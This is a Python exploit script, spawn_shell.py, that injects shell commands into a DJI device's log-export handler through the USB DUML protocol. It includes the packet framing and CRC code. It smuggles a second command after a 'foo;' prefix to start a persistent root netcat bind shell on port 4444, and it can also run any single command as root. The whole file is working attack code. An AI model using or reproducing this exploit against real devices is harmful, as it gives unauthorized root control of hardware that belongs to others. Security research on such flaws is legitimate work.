"""spawn_shell.py - start (or drive) the root shell via the dji_blackbox
external log-export RCE.

Wire: dst=0x1D, cmd_set=0x19, cmd_id=0x31
      payload = 01 02 00 <len> <shell string> 00

Usage:
    py -3.12 spawn_shell.py                 # start persistent listener on :4444
    py -3.12 spawn_shell.py --stop          # kill the listener
    py -3.12 spawn_shell.py --cmd "id"      # run one root command (reply only)

The command runs as uid 0 in SELinux domain u:r:dji_services:s0.
"""
import sys
import os
import time
import ctypes
import usb.core
import usb.util
import usb.control

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import crc_tables

VID = 0x2CA3
T8, T16 = crc_tables.T8, crc_tables.T16


def crc8(b):
    c = 0x77
    for x in b:
        c = T8[(c ^ x) & 0xFF]
    return c


def crc16(b):
    c = 0x3692
    for x in b:
        c = T16[(c ^ x) & 0xFF] ^ (c >> 8)
    return c & 0xFFFF


def frame(body):
    n = len(body) + 6
    hdr = bytes([0x55, n & 0xFF, ((n >> 8) & 3) | 4])
    f = hdr + bytes([crc8(hdr)]) + body
    c = crc16(f)
    return f + bytes([c & 0xFF, c >> 8])


def pkt(sender, dst, seq, cs, cid, payload, ack=0x40):
    return frame(bytes([sender, dst, seq & 0xFF, seq >> 8, ack, cs, cid]) + payload)


def body_of(fr):
    if len(fr) < 11 or fr[0] != 0x55:
        return None
    return fr[4:-2]


def parse_config(buf):
    ifaces = []
    cur = None
    i = 0
    while i + 2 <= len(buf):
        blen, btype = buf[i], buf[i + 1]
        if blen < 2:
            break
        if btype == 4 and i + blen >= 9:
            cur = [buf[i + 2], buf[i + 5], []]
            ifaces.append(cur)
        elif btype == 5 and i + blen >= 7 and cur is not None:
            cur[2].append((buf[i + 2], buf[i + 3]))
        i += blen
    return ifaces


SENDER = 0x2A


class Duml:
    def __init__(self):
        self.buf = b''

    def open(self):
        target = None
        for dev in usb.core.find(find_all=True):
            if dev.idVendor != VID:
                continue
            try:
                raw = usb.control.get_descriptor(dev, 512, 2, 0)
            except usb.core.USBError:
                continue
            ifs = parse_config(bytes(raw))
            for inum, cls, eps in ifs:
                addrs = [a for a, _ in eps]
                if 0x04 in addrs and 0x85 in addrs:
                    target = (dev, inum)
                    break
            if target:
                break
        if not target:
            raise SystemExit('no DUML interface found')
        dev, inum = target
        self.h = dev
        try:
            if dev.is_kernel_driver_active(inum):
                dev.detach_kernel_driver(inum)
        except (usb.core.USBError, NotImplementedError):
            pass
        try:
            usb.util.claim_interface(dev, inum)
        except usb.core.USBError:
            dev.set_configuration(1)
            usb.util.claim_interface(dev, inum)
        self.eo, self.ei = 0x04, 0x85
        print('[*] %04x:%04x iface %d out=0x%02x in=0x%02x' %
              (dev.idVendor, dev.idProduct, inum, self.eo, self.ei))
        hr = self.handshake()
        print('[*] handshake replies: %d' % len(hr))

    def handshake(self):
        INIT = [
            bytes([0x2A, 0x1F, 0x10, 0x27, 0x40, 0x00, 0x01]),
            bytes([0x2A, 0x5C, 0x11, 0x27, 0x40, 0x00, 0x51, 0x04]),
            bytes([0x2A, 0x9C, 0x12, 0x27, 0x42, 0x00, 0x32, 0x00]),
            bytes([0x2A, 0x9C, 0x13, 0x27, 0x42, 0x00, 0x32, 0x31, 0x31, 0x00, 0x00, 0x00]),
        ]
        for b in INIT:
            self.h.write(self.eo, b, timeout=500)
        for i in range(24):
            b = bytes([0x2A, 0xBC, (0x14 + i) & 0xFF, 0x27, 0x40, 0x00,
                       0x4F, 0x01, 0x00, i, 0x00, 0x00, 0xE8, 0x03, 0x00, 0x00])
            self.h.write(self.eo, b, timeout=500)
        return self.drain(500)

    def drain(self, ms, on_frame=None):
        got = []
        end = time.time() + ms / 1000.0
        while time.time() < end:
            try:
                r = bytes(self.h.read(self.ei, 4096, timeout=60))
            except usb.core.USBError:
                continue
            self.buf += r
            while True:
                fi = self.buf.find(b'\x55')
                if fi < 0:
                    self.buf = b''
                    break
                if fi:
                    self.buf = self.buf[fi:]
                if len(self.buf) < 12:
                    break
                vl = self.buf[1] | (self.buf[2] << 8)
                whole = vl & 0x3FF
                if whole < 12 or len(self.buf) < whole:
                    if whole > 1100:
                        self.buf = self.buf[1:]
                        continue
                    break
                fr = self.buf[:whole]
                self.buf = self.buf[whole:]
                got.append(fr)
                if on_frame:
                    on_frame(fr)
        return got

    def close(self):
        try:
            usb.util.dispose_resources(self.h)
        except Exception:
            pass


DST = 0x1D
CS = 0x19
CID = 0x31
PREFIX = 'foo'          # satisfies the handler's dedup strncmp

SHELL_CMD = (
    PREFIX + ';(while true; do /system/xbin/busybox nc -l -p 4444 '
    '-e /system/bin/sh; done 2>/dev/null &)'
)
STOP_CMD = PREFIX + ";pkill -f 'busybox nc -l -p 4444'"


def build(path):
    b = path.encode()
    if not b:
        raise SystemExit('empty command')
    if len(b) > 0xFF:
        raise SystemExit('command too long (%d > 255)' % len(b))
    return bytes([0x01, 0x02, 0x00, len(b)]) + b + b'\x00'


def send(path, wait_ms=2000):
    d = Duml()
    d.open()
    try:
        d.drain(200)
        f = pkt(0x0A, DST, 0x9000, CS, CID, build(path), 0x40)
        try:
            rc = d.h.write(d.eo, f, timeout=800)
        except usb.core.USBError:
            rc = -1
        out = []

        def on(fr):
            b = body_of(fr)
            if not b or len(b) < 7:
                return
            if b[5] == CS and b[6] == CID:
                out.append((b[4], b[7:]))
        d.drain(wait_ms, on)
        return rc, out
    finally:
        d.close()


def main():
    a = sys.argv[1:]
    if a and a[0] in ('--stop', 'stop'):
        rc, out = send(STOP_CMD)
        print('stop ->', ' | '.join('ack=%02x %s' % (x, p[:40].hex()) for x, p in out) or 'no reply')
        return
    if a and a[0] in ('--cmd', 'cmd'):
        if len(a) < 2:
            raise SystemExit('usage: spawn_shell.py --cmd "<shell command>"')
        path = PREFIX + ';' + a[1]
        rc, out = send(path)
        print('cmd ->', ' | '.join('ack=%02x %s' % (x, p[:80].hex()) for x, p in out) or 'no reply')
        return

    # kill any previous listener first so we don't end up with two
    # competing `while true; nc -l` loops spinning on the same port
    send(STOP_CMD, wait_ms=1000)
    time.sleep(0.6)
    rc, out = send(SHELL_CMD)
    print('spawn ->', ' | '.join('ack=%02x %s' % (x, p[:40].hex()) for x, p in out) or 'no reply')
    print('[*] now run:  nc 192.168.42.2 4444')


if __name__ == '__main__':
    main()
